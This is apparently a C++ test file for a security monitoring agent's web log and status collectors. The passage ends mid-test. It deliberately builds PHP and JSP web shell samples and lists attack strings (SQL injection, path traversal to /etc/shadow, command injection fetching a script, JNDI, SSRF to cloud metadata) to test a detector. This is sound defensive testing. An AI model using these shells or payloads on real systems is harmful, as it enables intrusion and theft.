/*
 * Eclipse - Security Operations Center
 * Author: Rhythm113
 *
 * Tests for the web mode collectors (Phase 4) and the local HTTP and
 * FastCGI helpers they use.
 *
 * The web shell samples are put together from pieces at run time. Written
 * out in one string, antivirus scanners on developer machines quarantine
 * this file.
 */

#include <sys/stat.h>
#include <sys/time.h>
#include <unistd.h>

#include <algorithm>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <string>

#include "check.hpp"
#include "collectors/php.hpp"
#include "collectors/web.hpp"
#include "core/http.hpp"
#include "core/state.hpp"

using namespace eclipse;
using namespace eclipse::collectors;
using nlohmann::json;

namespace {

struct Drained {
  std::vector<Sample> samples;
  std::vector<Event> events;

  std::size_t count(const std::string& type) const {
    std::size_t n = 0;
    for (const auto& e : events) n += e.type == type ? 1 : 0;
    return n;
  }
  const Event* first(const std::string& type) const {
    for (const auto& e : events) {
      if (e.type == type) return &e;
    }
    return nullptr;
  }
  double metric(const std::string& name) const {
    for (const auto& s : samples) {
      if (s.name == name) return s.value;
    }
    return -1;
  }
};

Drained drain(Sink& sink) {
  Drained d;
  sink.drain(d.samples, d.events);
  return d;
}

std::string temp_dir(const char* tag) {
  auto p = std::string("/tmp/eclipse-web-") + tag + "-" + std::to_string(::getpid());
  std::filesystem::remove_all(p);
  std::filesystem::create_directories(p);
  return p;
}

void write(const std::string& path, const std::string& text) {
  std::ofstream f(path, std::ios::binary | std::ios::trunc);
  f << text;
}

void age(const std::string& path, long seconds) {
  struct timeval tv[2];
  tv[0].tv_sec = tv[1].tv_sec = ::time(nullptr) - seconds;
  tv[0].tv_usec = tv[1].tv_usec = 0;
  ::utimes(path.c_str(), tv);
}

/* PHP one-liner that decodes and runs a POST parameter. */
std::string php_shell_sample() {
  const std::string fn = std::string("ev") + "al";
  const std::string dec = std::string("base") + "64_" + "decode";
  const std::string var = std::string("$_") + "PO" + "ST";
  return "<?php @" + fn + "( " + dec + "(" + var + "['k'])); ?>";
}

/* JSP that runs a request parameter. */
std::string jsp_shell_sample() {
  const std::string rt = std::string("Runtime.get") + "Runtime()";
  const std::string ex = std::string(".ex") + "ec(";
  const std::string param = std::string("request.get") + "Parameter(\"c\")";
  return "<% " + rt + ex + param + "); %>";
}

const char* kTs = "[10/Nov/2026:12:34:56 +0000]";

std::string access(const std::string& ip, const std::string& target, int status,
                   const std::string& ua = "Mozilla/5.0") {
  return ip + " - - " + kTs + " \"GET " + target + " HTTP/1.1\" " + std::to_string(status) + " 100 \"-\" \"" + ua +
         "\"";
}

}

/* ---------------- parsers ---------------- */

TEST_CASE("web: clf time") {
  std::int64_t ms = 0;
  CHECK(parse_clf_time("10/Nov/2026:12:34:56 +0000", ms));
  CHECK_EQ(ms, 1794314096000LL);
  CHECK(parse_clf_time("10/Nov/2026:12:34:56 +0200", ms));
  CHECK_EQ(ms, 1794306896000LL);
  CHECK(!parse_clf_time("10/Foo/2026:12:34:56 +0000", ms));
  CHECK(!parse_clf_time("garbage", ms));
}

TEST_CASE("web: access log formats") {
  AccessLine a;
  CHECK(parse_access_line("203.0.113.9 - - [10/Nov/2026:12:34:56 +0000] \"GET /index.php?id=1 HTTP/1.1\" 200 512 "
                          "\"https://example.com/\" \"Mozilla/5.0 (X11)\"",
                          a));
  CHECK_EQ(a.client, std::string("203.0.113.9"));
  CHECK_EQ(a.method, std::string("GET"));
  CHECK_EQ(a.target, std::string("/index.php?id=1"));
  CHECK_EQ(a.status, 200);
  CHECK_EQ(a.bytes, 512u);
  CHECK_EQ(a.user_agent, std::string("Mozilla/5.0 (X11)"));
  CHECK_EQ(a.ts, 1794314096000LL);
  CHECK(a.vhost.empty());

  /* Apache vhost_combined. */
  CHECK(parse_access_line("shop.example.com:443 198.51.100.4 - bob [10/Nov/2026:12:34:56 +0000] \"POST /cart "
                          "HTTP/2.0\" 302 - \"-\" \"curl/8.5\"",
                          a));
  CHECK_EQ(a.vhost, std::string("shop.example.com:443"));
  CHECK_EQ(a.client, std::string("198.51.100.4"));
  CHECK_EQ(a.status, 302);
  CHECK_EQ(a.bytes, 0u);

  /* Tomcat common format, no referer or agent. */
  CHECK(parse_access_line("10.0.0.5 - - [10/Nov/2026:12:34:56 +0000] \"GET /app/ HTTP/1.1\" 404 -", a));
  CHECK_EQ(a.status, 404);
  CHECK(a.user_agent.empty());

  /* nginx logs "-" with status 400 for garbage on the socket. */
  CHECK(parse_access_line("192.0.2.1 - - [10/Nov/2026:12:34:56 +0000] \"-\" 400 0 \"-\" \"-\"", a));
  CHECK_EQ(a.status, 400);
  CHECK(a.method.empty());

  CHECK(!parse_access_line("not a log line", a));
  CHECK(!parse_access_line("1.2.3.4 - - [10/Nov/2026:12:34:56 +0000] \"GET / HTTP/1.1\" abc 1", a));
}

TEST_CASE("web: decoding and query stripping") {
  CHECK_EQ(url_decode_lower("/A%20B+C"), std::string("/a b c"));
  CHECK_EQ(url_decode_lower("%252E%252E%252F"), std::string("../"));
  CHECK_EQ(url_decode_lower("%zz"), std::string("%zz"));
  CHECK_EQ(strip_query("/login.php?user=a&pass=b"), std::string("/login.php"));
  CHECK_EQ(strip_query("/a;jsessionid=XYZ"), std::string("/a"));
}

TEST_CASE("web: attack patterns") {
  CHECK_EQ(attack_kind("/?x=${jndi:ldap://203.0.113.1/a}", ""), std::string("jndi"));
  CHECK_EQ(attack_kind("/", "${jndi:ldap://x/y}"), std::string("jndi"));
  CHECK_EQ(attack_kind("/item.php?id=1%20UNION%20SELECT%20password%20FROM%20users", ""), std::string("sqli"));
  CHECK_EQ(attack_kind("/item.php?id=1+union%2F%2A%2A%2Fselect+1", ""), std::string("sqli"));
  CHECK_EQ(attack_kind("/item.php?id=1'%20or%20'1'='1", ""), std::string("sqli"));
  CHECK_EQ(attack_kind("/download?f=../../etc/passwd", ""), std::string("traversal"));
  CHECK_EQ(attack_kind("/download?f=%252e%252e%252fetc%252fshadow", ""), std::string("traversal"));
  CHECK_EQ(attack_kind("/ping?host=127.0.0.1;wget%20http://x/s.sh", ""), std::string("cmd_injection"));
  CHECK_EQ(attack_kind("/cgi-bin/x", "() { :; }; /bin/bash -c id"), std::string("cmd_injection"));
  /* PLAN 16.2.4 AC27c.6: a command after a separator, also at the end. */
  for (const char* t : {"/cmdinj.php?host=127.0.0.1;id", "/cmdinj.php?host=127.0.0.1%3Bid",
                        "/p?h=1.1.1.1|whoami", "/p?h=x%7C%7Cuname%20-a", "/p?h=x%26%26id", "/p?h=x%0aid",
                        "/p?h=x;%20cat%20/etc/passwd", "/p?h=%60id%60", "/p?h=x;sleep%205"}) {
    CHECK_EQ(attack_kind(t, ""), std::string("cmd_injection"));
  }
  /* Not a command: a lone '&' separates parameters, words must end. */
  for (const char* t : {"/item.php?a=1&id=5", "/item.php?a=1;idx=2", "/x;jsessionid=ABC?q=1", "/p?q=cats;dogs",
                        "/p?q=rock&roll", "/p?sort=id&dir=asc"}) {
    CHECK_EQ(attack_kind(t, ""), std::string(""));
  }
  CHECK_EQ(attack_kind("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", ""), std::string("xss"));
  CHECK_EQ(attack_kind("/.env", ""), std::string("sensitive_file"));
  CHECK_EQ(attack_kind("/.git/config", ""), std::string("sensitive_file"));
  CHECK_EQ(attack_kind("/backup.sql", ""), std::string("sensitive_file"));
  CHECK_EQ(attack_kind("/", "sqlmap/1.7.2#stable (https://sqlmap.org)"), std::string("scanner"));
  CHECK_EQ(attack_kind("/", "Mozilla/5.0 (Windows NT 10.0) Nikto"), std::string("scanner"));

  CHECK_EQ(attack_kind("/index.php?page=php://filter/convert.base64-encode/resource=index", ""),
           std::string("file_inclusion"));
  CHECK_EQ(attack_kind("/index.php?file=phar://uploads/a.jpg", ""), std::string("file_inclusion"));
  CHECK_EQ(attack_kind("/index.php?page=http://203.0.113.5/shell.txt?", ""), std::string("file_inclusion"));
  CHECK_EQ(attack_kind("/view.php?include=https://evil.example/x", ""), std::string("file_inclusion"));
  CHECK_EQ(attack_kind("/fetch?url=http://169.254.169.254/latest/meta-data/", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/fetch?url=http%3A%2F%2F127.0.0.1%3A6379%2F", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/proxy?u=http://good.example@10.0.0.5/admin", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/img?src=http://[::1]:8080/", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/img?src=http://172.20.1.1/", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/img?src=http://2130706433/", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/hook?to=gopher://203.0.113.9:25/_HELO", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/q?host=metadata.google.internal", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("http://169.254.169.254/latest/meta-data/", ""), std::string("ssrf"));
  CHECK_EQ(attack_kind("/login?next=https://www.example.com/home", "Mozilla/5.0"), std::string(""));
  CHECK_EQ(attack_kind("/img?src=http://172.40.1.1/a.png", "Mozilla/5.0"), std::string(""));
  CHECK_EQ(attack_kind("/docs/http://notes", "Mozilla/5.0"), std::string(""));

  CHECK(login_path("/wp-login.php"));
  CHECK(login_path("/api/v1/auth/token"));
  CHECK(login_path("/admin/"));
  CHECK(!login_path("/static/app.css"));

  CHECK_EQ(attack_kind("/index.php?page=about&lang=en", "Mozilla/5.0"), std::string(""));
  CHECK_EQ(attack_kind("/wp-content/uploads/2026/11/photo.jpg", "Mozilla/5.0"), std::string(""));
  CHECK_EQ(attack_kind("/search?q=select+a+union+rep", "Mozilla/5.0"), std::string(""));
  CHECK_EQ(attack_kind("/static/app.min.js?v=3", "Mozilla/5.0"), std::string(""));
}

TEST_CASE("web: error log lines") {
  ErrorLine e;
  CHECK(parse_error_line("[Tue Nov 10 12:34:56.123456 2026] [core:error] [pid 1234:tid 5678] [client "
                         "203.0.113.9:51234] AH00037: Symbolic link not allowed or link target not accessible: "
                         "/var/www/x",
                         e));
  CHECK_EQ(e.level, std::string("error"));
  CHECK_EQ(e.kind, std::string("server"));
  CHECK_EQ(e.client, std::string("203.0.113.9"));
  CHECK_EQ(e.severity, 4);
  CHECK(e.message.rfind("AH00037", 0) == 0);

  CHECK(!parse_error_line("[Tue Nov 10 12:34:56.123456 2026] [mpm_event:notice] [pid 1:tid 2] AH00489: resuming", e));

  CHECK(parse_error_line("[Tue Nov 10 12:34:56.123456 2026] [php:error] [pid 9] [client 192.0.2.7:4000] PHP Fatal "
                         "error:  Uncaught Error: Call to undefined function x() in /var/www/a.php:3",
                         e));
  CHECK_EQ(e.kind, std::string("php_fatal"));
  CHECK_EQ(e.severity, 6);
  CHECK_EQ(e.client, std::string("192.0.2.7"));
  /* Found by fuzz_logs: a 20 digit port overflowed the digit reader. */
  CHECK(parse_error_line("[Tue Nov 10 12:34:56.123456 2026] [php:error] [pid 9] [client 192.0.2.7:40666666666666666600]"
                         " PHP Fatal error: x",
                         e));
  CHECK_EQ(e.client, std::string("192.0.2.7"));

  CHECK(parse_error_line("2026/11/10 12:34:56 [error] 12#12: *3 open() \"/var/www/html/x\" failed (2: No such file "
                         "or directory), client: 203.0.113.9, server: _, request: \"GET /x HTTP/1.1\"",
                         e));
  CHECK_EQ(e.level, std::string("error"));
  CHECK_EQ(e.client, std::string("203.0.113.9"));
  CHECK(!parse_error_line("2026/11/10 12:34:56 [warn] 12#12: *3 an upstream response is buffered", e));
  CHECK(parse_error_line("2026/11/10 12:34:56 [crit] 12#12: *3 connect() to unix:/run/php/php8.3-fpm.sock failed", e));
  CHECK_EQ(e.severity, 6);
  CHECK(parse_error_line("2026/11/10 12:34:56 [error] 12#12: *5 FastCGI sent in stderr: \"PHP message: PHP Fatal "
                         "error:  Allowed memory size exhausted\", client: 198.51.100.2",
                         e));
  CHECK_EQ(e.kind, std::string("php_fatal"));

  CHECK(parse_error_line("10-Nov-2026 12:34:56.789 SEVERE [main] org.apache.catalina.startup.HostConfig.deployWAR "
                         "Error deploying web application archive [/opt/tomcat/webapps/x.war]",
                         e));
  CHECK_EQ(e.level, std::string("severe"));
  CHECK_EQ(e.severity, 4);
  CHECK(!parse_error_line("10-Nov-2026 12:34:56.789 INFO [main] org.apache.catalina.startup.Catalina.start Server "
                          "startup in [812] milliseconds",
                          e));
  CHECK(parse_error_line("Exception in thread \"http-nio-8080-exec-3\" java.lang.OutOfMemoryError: Java heap space",
                         e));
  CHECK_EQ(e.kind, std::string("oom"));
  CHECK_EQ(e.severity, 9);
  CHECK(!parse_error_line("\tat org.apache.catalina.core.StandardWrapperValve.invoke(StandardWrapperValve.java:1)", e));
  CHECK(!parse_error_line("Caused by: java.io.IOException: x", e));
}

TEST_CASE("web: apache mod_status") {
  ApacheStatus st;
  std::string text = "Total Accesses: 10\nBusyWorkers: 3\nIdleWorkers: 47\nReqPerSec: .25\nScoreboard: " +
                     std::string(400, '.') + "\n";
  CHECK(parse_apache_status(text, st));
  CHECK_EQ(st.busy, 3.0);
  CHECK_EQ(st.idle, 47.0);
  CHECK_EQ(st.slots, 400.0);
  CHECK_EQ(st.req_per_sec, 0.25);
  CHECK(!parse_apache_status("<html>Not Found</html>", st));
}

TEST_CASE("web: php-fpm status") {
  FpmStatus st;
  CHECK(parse_fpm_status("{\"pool\":\"www\",\"process manager\":\"dynamic\",\"start time\":1700000000,\"start "
                         "since\":100,\"accepted conn\":12,\"listen queue\":1,\"max listen queue\":0,\"listen queue "
                         "len\":0,\"idle processes\":2,\"active processes\":1,\"total processes\":3,\"max active "
                         "processes\":1,\"max children reached\":4,\"slow requests\":5}",
                         st));
  CHECK_EQ(st.pool, std::string("www"));
  CHECK_EQ(st.start_time, 1700000000LL);
  CHECK_EQ(st.active, 1.0);
  CHECK_EQ(st.idle, 2.0);
  CHECK_EQ(st.total, 3.0);
  CHECK_EQ(st.listen_queue, 1.0);
  CHECK_EQ(st.accepted, 12u);
  CHECK_EQ(st.max_children_reached, 4u);
  CHECK_EQ(st.slow_requests, 5u);
  CHECK(!parse_fpm_status("pool: www", st));
  CHECK(!parse_fpm_status("{\"x\":1}", st));
}

TEST_CASE("web: tomcat manager") {
  std::vector<TomcatApp> apps;
  CHECK(parse_tomcat_list("OK - Listed applications for virtual host [localhost]\n/:running:0:ROOT\n"
                          "/manager:running:1:manager\n/shop:stopped:0:shop##2\n",
                          apps));
  CHECK_EQ(apps.size(), 3u);
  if (apps.size() == 3) {
    CHECK_EQ(apps[0].path, std::string("/"));
    CHECK_EQ(apps[1].sessions, 1u);
    CHECK_EQ(apps[2].state, std::string("stopped"));
    CHECK_EQ(apps[2].name, std::string("shop##2"));
  }
  CHECK(!parse_tomcat_list("FAIL - Unknown command", apps));

  TomcatStatus st;
  CHECK(parse_tomcat_status("<?xml version=\"1.0\" encoding=\"utf-8\"?><status><jvm><memory free='100' total='300' "
                            "max='1000'/><memorypool name='x' type='Heap memory' usageInit='1' usageCommitted='2' "
                            "usageMax='3' usageUsed='1'/></jvm><connector name='\"http-nio-8080\"'><threadInfo  "
                            "maxThreads=\"200\" currentThreadCount=\"10\" currentThreadsBusy=\"2\" /></connector>"
                            "<connector name='\"ajp-nio-8009\"'><threadInfo maxThreads=\"-1\" "
                            "currentThreadCount=\"0\" currentThreadsBusy=\"0\" /></connector></status>",
                            st));
  CHECK(st.has_memory);
  CHECK_EQ(st.heap_free, 100.0);
  CHECK_EQ(st.heap_max, 1000.0);
  CHECK_EQ(st.threads_max, 200.0);
  CHECK_EQ(st.threads_busy, 2.0);
  CHECK_EQ(st.connectors.size(), 2u);
  if (!st.connectors.empty()) CHECK_EQ(st.connectors[0], std::string("http-nio-8080"));
}

TEST_CASE("web: php.ini, indicators and extensions") {
  CHECK_EQ(parse_gc_maxlifetime("[Session]\n; session.gc_maxlifetime = 99\nsession.gc_maxlifetime = 7200\n"), 7200);
  CHECK_EQ(parse_gc_maxlifetime("session.gc_maxlifetime=\"600\"\n"), 600);
  CHECK_EQ(parse_gc_maxlifetime("memory_limit = 128M\n"), 0);

  auto hits = shell_indicators(php_shell_sample());
  CHECK(!hits.empty());
  const std::string want = std::string("ev") + "al(base" + "64_decode";
  CHECK(std::find(hits.begin(), hits.end(), want) != hits.end());
  CHECK(!shell_indicators(jsp_shell_sample()).empty());
  CHECK(shell_indicators("<?php echo 'hello world'; ?>").empty());

  std::string ext;
  CHECK(watched_extension("shell.PHP", ext));
  CHECK_EQ(ext, std::string("php"));
  CHECK(watched_extension("app.war", ext));
  CHECK(watched_extension("x.phtml", ext));
  CHECK(!watched_extension("photo.php.jpg", ext));
  CHECK(!watched_extension("README", ext));
  CHECK(!watched_extension("style.css", ext));
}

/* ---------------- http helpers ---------------- */

TEST_CASE("http: urls and encoding") {
  http::Url u;
  CHECK(http::parse_url("http://127.0.0.1:8080/manager/text", u));
  CHECK_EQ(u.host, std::string("127.0.0.1"));
  CHECK_EQ(u.port, 8080);
  CHECK_EQ(u.target, std::string("/manager/text"));
  CHECK(http::parse_url("http://localhost", u));
  CHECK_EQ(u.port, 80);
  CHECK_EQ(u.target, std::string("/"));
  CHECK(http::parse_url("http://[::1]:81/server-status?auto", u));
  CHECK_EQ(u.host, std::string("::1"));
  CHECK_EQ(u.target, std::string("/server-status?auto"));
  CHECK(!http::parse_url("https://127.0.0.1/", u));
  CHECK(!http::parse_url("http://user:pw@127.0.0.1/", u));

  CHECK(http::is_loopback("127.0.0.1"));
  CHECK(http::is_loopback("127.1.2.3"));
  CHECK(http::is_loopback("::1"));
  CHECK(http::is_loopback("localhost"));
  CHECK(!http::is_loopback("10.0.0.1"));
  CHECK(!http::is_loopback("127.example.com"));

  CHECK_EQ(http::base64("user:pass"), std::string("dXNlcjpwYXNz"));
  CHECK_EQ(http::base64("a"), std::string("YQ=="));
  CHECK_EQ(http::base64("ab"), std::string("YWI="));

  std::string body;
  CHECK(http::dechunk("4\r\nWiki\r\n5\r\npedia\r\n0\r\n\r\n", body));
  CHECK_EQ(body, std::string("Wikipedia"));
  CHECK(!http::dechunk("zz\r\nx", body));

  auto p = http::fcgi_pair("A", "bc");
  CHECK_EQ(p, std::string("\x01\x02" "Abc", 5));
  auto lp = http::fcgi_pair("N", std::string(200, 'v'));
  CHECK_EQ(lp.size(), 1u + 4u + 1u + 200u);
  CHECK_EQ(static_cast<unsigned>(static_cast<unsigned char>(lp[1])), 0x80u);
  CHECK_EQ(static_cast<unsigned>(static_cast<unsigned char>(lp[4])), 200u);
}

TEST_CASE("http: responses") {
  http::Response r;
  CHECK(http::parse_response("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\nhello", r));
  CHECK_EQ(r.status, 200);
  CHECK_EQ(r.body, std::string("hello"));
  CHECK(http::parse_response("HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n", r));
  CHECK_EQ(r.body, std::string("hello"));
  CHECK(http::parse_response("HTTP/1.0 401 Unauthorized\r\n\r\n", r));
  CHECK_EQ(r.status, 401);

  http::Response c;
  CHECK(http::parse_cgi_response("Status: 404 Not Found\r\nContent-type: text/html\r\n\r\nnope", c));
  CHECK_EQ(c.status, 404);
  CHECK_EQ(c.body, std::string("nope"));
  http::Response d;
  CHECK(http::parse_cgi_response("Content-type: application/json\r\n\r\n{}", d));
  CHECK_EQ(d.status, 200);
  CHECK_EQ(d.body, std::string("{}"));
}

TEST_CASE("http: refuses non-loopback hosts") {
  auto r = http::get("http://192.0.2.1/server-status", "", "", 500);
  CHECK(!r.ok);
  auto f = http::fcgi_get("fcgi:192.0.2.1:9000", "/status", "json", 500);
  CHECK(!f.ok);
}

/* ---------------- log collector ---------------- */

TEST_CASE("web-log: minute summary, attacks, scans and 5xx bursts") {
  WebConfig cfg;
  cfg.scan_4xx = 5;
  cfg.min_5xx = 3;
  StateStore st("");
  WebLogCollector c("php-nginx", cfg, &st);
  Sink sink;
  const std::int64_t t0 = 1794314100000LL;

  for (int i = 0; i < 3; ++i) {
    c.handle_access(access("203.0.113.9", "/item.php?id=1%20UNION%20SELECT%20pw&token=secret", 200), t0, sink);
  }
  auto first = drain(sink);
  CHECK_EQ(first.count("web.attack"), 1u);
  if (auto* e = first.first("web.attack")) {
    CHECK_EQ(e->fields.value("kind", std::string()), std::string("sqli"));
    CHECK_EQ(e->fields.value("path", std::string()), std::string("/item.php"));
    CHECK_EQ(e->severity, 7);
    CHECK_EQ(e->fields["count"].get<int>(), 1);
  }

  for (int i = 0; i < 6; ++i) c.handle_access(access("198.51.100.7", "/missing" + std::to_string(i), 404), t0, sink);
  for (int i = 0; i < 4; ++i) {
    c.handle_access(access("192.0.2.1", "/api/orders?id=" + std::to_string(i), 500), t0, sink);
  }
  /* The agent's own status requests are left out. */
  c.handle_access(access("127.0.0.1", "/server-status?auto", 200), t0, sink);
  c.handle_access(access("127.0.0.1", "/status?json", 200), t0, sink);
  c.handle_access("garbage line", t0, sink);

  c.close_minute(t0 + 60000, sink);
  auto d = drain(sink);
  CHECK_EQ(d.metric("web.requests"), 13.0);
  CHECK_EQ(d.metric("web.status_4xx"), 6.0);
  CHECK_EQ(d.metric("web.status_5xx"), 4.0);
  CHECK_EQ(d.metric("web.attacks"), 3.0);
  CHECK_EQ(d.metric("web.clients"), 3.0);
  CHECK_EQ(d.count("web.5xx.burst"), 1u);
  if (auto* e = d.first("web.5xx.burst")) {
    CHECK_EQ(e->fields["top_paths"][0]["path"].get<std::string>(), std::string("/api/orders"));
  }
  CHECK_EQ(d.count("web.scan"), 1u);
  if (auto* e = d.first("web.scan")) {
    CHECK_EQ(e->fields.value("src_ip", std::string()), std::string("198.51.100.7"));
    CHECK(!e->fields["sample_paths"].empty());
  }
  CHECK_EQ(d.count("web.attack"), 1u);
  if (auto* e = d.first("web.attack")) {
    CHECK(e->fields.value("continued", false));
    CHECK_EQ(e->fields["count"].get<int>(), 2);
  }
  auto section = sink.sections()["web_traffic"];
  CHECK_EQ(section["requests"].get<int>(), 13);
  CHECK_EQ(section["unparsed"].get<int>(), 1);
  CHECK_EQ(section["top_4xx_clients"][0]["ip"].get<std::string>(), std::string("198.51.100.7"));

  /* A new minute starts from zero. */
  c.close_minute(t0 + 120000, sink);
  auto e = drain(sink);
  CHECK_EQ(e.metric("web.requests"), 0.0);
  CHECK_EQ(e.events.size(), 0u);
}

TEST_CASE("web-log: login bursts") {
  WebConfig cfg;
  cfg.auth_fail = 3;
  StateStore st("");
  WebLogCollector c("php-nginx", cfg, &st);
  Sink sink;
  const std::int64_t t0 = 1794314100000LL;
  for (int i = 0; i < 4; ++i) c.handle_access(access("203.0.113.50", "/wp-login.php", 401), t0, sink);
  c.handle_access(access("203.0.113.50", "/xmlrpc.php?x=1", 403), t0, sink);
  c.handle_access(access("203.0.113.50", "/wp-login.php", 200), t0, sink);
  /* 401 away from login paths and too few login failures stay quiet. */
  for (int i = 0; i < 5; ++i) c.handle_access(access("198.51.100.8", "/private/report.pdf", 401), t0, sink);
  for (int i = 0; i < 2; ++i) c.handle_access(access("192.0.2.8", "/user/login", 403), t0, sink);
  c.close_minute(t0 + 60000, sink);
  auto d = drain(sink);
  CHECK_EQ(d.count("web.auth.burst"), 1u);
  if (auto* e = d.first("web.auth.burst")) {
    CHECK_EQ(e->fields.value("src_ip", std::string()), std::string("203.0.113.50"));
    CHECK_EQ(e->fields["count"].get<int>(), 5);
    CHECK_EQ(e->fields["requests"].get<int>(), 6);
    CHECK_EQ(e->fields["sample_paths"].size(), 2u);
    CHECK_EQ(e->severity, 7);
  }
}

TEST_CASE("web-log: error events are rate limited") {
  WebConfig cfg;
  StateStore st("");
  WebLogCollector c("php-apache", cfg, &st);
  Sink sink;
  for (int i = 0; i < 35; ++i) {
    c.handle_error("[Tue Nov 10 12:34:56.1 2026] [core:error] [pid 1] AH00037: x" + std::to_string(i),
                   "/var/log/apache2/error.log", 1794314100000LL, sink);
  }
  c.handle_error("[Tue Nov 10 12:34:56.1 2026] [core:info] [pid 1] nothing", "/var/log/apache2/error.log",
                 1794314100000LL, sink);
  auto d = drain(sink);
  CHECK_EQ(d.count("web.error"), 30u);
  c.close_minute(1794314160000LL, sink);
  auto m = drain(sink);
  CHECK_EQ(m.metric("web.log_errors"), 35.0);
  CHECK_EQ(sink.sections()["web_traffic"]["errors_suppressed"].get<int>(), 5);
}

TEST_CASE("web-log: request rate spike") {
  WebConfig cfg;
  cfg.min_rps = 20;
  StateStore st("");
  WebLogCollector c("php-nginx", cfg, &st);
  Sink sink;
  std::int64_t t = 1794314100000LL;
  for (int b = 0; b < 70; ++b) {
    for (int i = 0; i < 10; ++i) c.handle_access(access("198.51.100.1", "/", 200), t, sink);
    t += 10000;
    c.close_bucket(t, sink);
  }
  CHECK_EQ(drain(sink).count("web.spike.start"), 0u);
  for (int b = 0; b < 3; ++b) {
    for (int i = 0; i < 1000; ++i) c.handle_access(access("203.0.113.66", "/", 200), t, sink);
    t += 10000;
    c.close_bucket(t, sink);
  }
  auto d = drain(sink);
  CHECK_EQ(d.count("web.spike.start"), 1u);
  if (auto* e = d.first("web.spike.start")) {
    CHECK_EQ(e->severity, 8);
    CHECK_EQ(e->fields["top_clients"][0]["ip"].get<std::string>(), std::string("203.0.113.66"));
  }
  for (int b = 0; b < 10; ++b) {
    t += 10000;
    c.close_bucket(t, sink);
  }
  CHECK_EQ(drain(sink).count("web.spike.end"), 1u);
}

TEST_CASE("web-log: follows the access log from its end") {
  auto dir = temp_dir("tail");
  auto log = dir + "/access.log";
  write(log, access("192.0.2.9", "/old", 200) + "\n");
  WebConfig cfg;
  cfg.access_log = log;
  cfg.error_log = dir + "/error.log";
  StateStore st("");
  WebLogCollector c("php-nginx", cfg, &st);
  Sink sink;
  /* The start of the minute: the lines read a second later belong to the
     same one at any time of day. */
  const auto now = wall_now_ms() / 60000 * 60000;
  c.tick(now, sink);
  {
    std::ofstream f(log, std::ios::app);
    f << access("192.0.2.9", "/.env", 404) << "\n" << access("192.0.2.9", "/ok", 200) << "\npartial";
  }
  c.tick(now + 1000, sink);
  auto d = drain(sink);
  CHECK_EQ(d.count("web.attack"), 1u);
  c.close_minute(now + 61000, sink);
  CHECK_EQ(drain(sink).metric("web.requests"), 2.0);
  auto cursor = st.get("web_access_0");
  CHECK(cursor.is_object());
  if (cursor.is_object()) CHECK_EQ(cursor["path"].get<std::string>(), log);
  std::filesystem::remove_all(dir);
}

/* ---------------- status collector ---------------- */

TEST_CASE("web-status: php sessions") {
  auto dir = temp_dir("sess");
  write(dir + "/sess_aaa", "x");
  write(dir + "/sess_bbb", "y");
  write(dir + "/sess_old", "z");
  age(dir + "/sess_old", 7200);
  write(dir + "/not_a_session", "");
  WebConfig cfg;
  cfg.php_session_path = dir;
  cfg.session_lifetime_sec = 1440;
  StateStore st("");
  WebStatusCollector c("php-apache", cfg, &st, "");
  Sink sink;
  auto a = c.php_sessions(wall_now_ms(), sink);
  CHECK(a["ok"].get<bool>());
  CHECK_EQ(a["active"].get<int>(), 2);
  CHECK_EQ(drain(sink).metric("web.sessions.created"), -1.0);

  std::filesystem::remove(dir + "/sess_aaa");
  write(dir + "/sess_ccc", "w");
  write(dir + "/sess_ddd", "w");
  auto b = c.php_sessions(wall_now_ms(), sink);
  CHECK_EQ(b["active"].get<int>(), 3);
  CHECK_EQ(b["created"].get<int>(), 2);
  CHECK_EQ(b["expired"].get<int>(), 1);
  auto d = drain(sink);
  CHECK_EQ(d.metric("web.sessions.active"), 3.0);
  CHECK_EQ(d.metric("web.sessions.created"), 2.0);
  CHECK_EQ(d.metric("web.sessions.expired"), 1.0);

  WebConfig missing;
  missing.php_session_path = dir + "/nope";
  WebStatusCollector m("php-nginx", missing, &st, "");
  CHECK(!m.php_sessions(wall_now_ms(), sink)["ok"].get<bool>());
  std::filesystem::remove_all(dir);
}

TEST_CASE("web-status: session lifetime from php.ini") {
  auto dir = temp_dir("ini");
  std::filesystem::create_directories(dir + "/etc/php/8.3/fpm");
  write(dir + "/etc/php/8.3/fpm/php.ini", "[Session]\nsession.gc_maxlifetime = 3600\n");
  /* No php-fpm binary and no pool: the configured folder is watched. */
  auto sess = dir + "/var/lib/php/sessions";
  std::filesystem::create_directories(sess);
  write(sess + "/sess_x", "1");
  age(sess + "/sess_x", 2000);
  WebConfig cfg;
  StateStore st("");
  WebStatusCollector c("php-nginx", cfg, &st, "", dir);
  Sink sink;
  auto r = c.php_sessions(wall_now_ms(), sink);
  CHECK_EQ(r["lifetime_sec"].get<int>(), 3600);
  CHECK_EQ(r["active"].get<int>(), 1);
  std::filesystem::remove_all(dir);
}

TEST_CASE("web-status: webroot scan") {
  auto root = temp_dir("root");
  auto state = temp_dir("state");
  std::filesystem::create_directories(root + "/inc/deep");
  write(root + "/index.php", "<?php echo 'hello'; ?>");
  write(root + "/inc/deep/lib.php", "<?php function f() { return 1; } ?>");
  write(root + "/style.css", "body{}");
  CHECK_EQ(::symlink("/etc", (root + "/etc-link").c_str()), 0);
  WebConfig cfg;
  cfg.webroot = root;
  StateStore st("");
  Sink sink;
  {
    WebStatusCollector c("php-apache", cfg, &st, state);
    auto r = c.scan_webroot(wall_now_ms(), sink);
    CHECK(r["ok"].get<bool>());
    CHECK_EQ(r["files"].get<int>(), 2);
    auto d = drain(sink);
    CHECK_EQ(d.count("web.baseline.created"), 1u);
    CHECK_EQ(d.events.size(), 1u);
  }
  CHECK(std::filesystem::exists(state + "/webroot-baseline.json"));
  struct stat bst {};
  ::stat((state + "/webroot-baseline.json").c_str(), &bst);
  CHECK_EQ(static_cast<unsigned>(bst.st_mode & 0777), 0600u);

  /* A new instance continues from the saved baseline. */
  WebStatusCollector c("php-apache", cfg, &st, state);
  write(root + "/inc/deep/x.php", php_shell_sample());
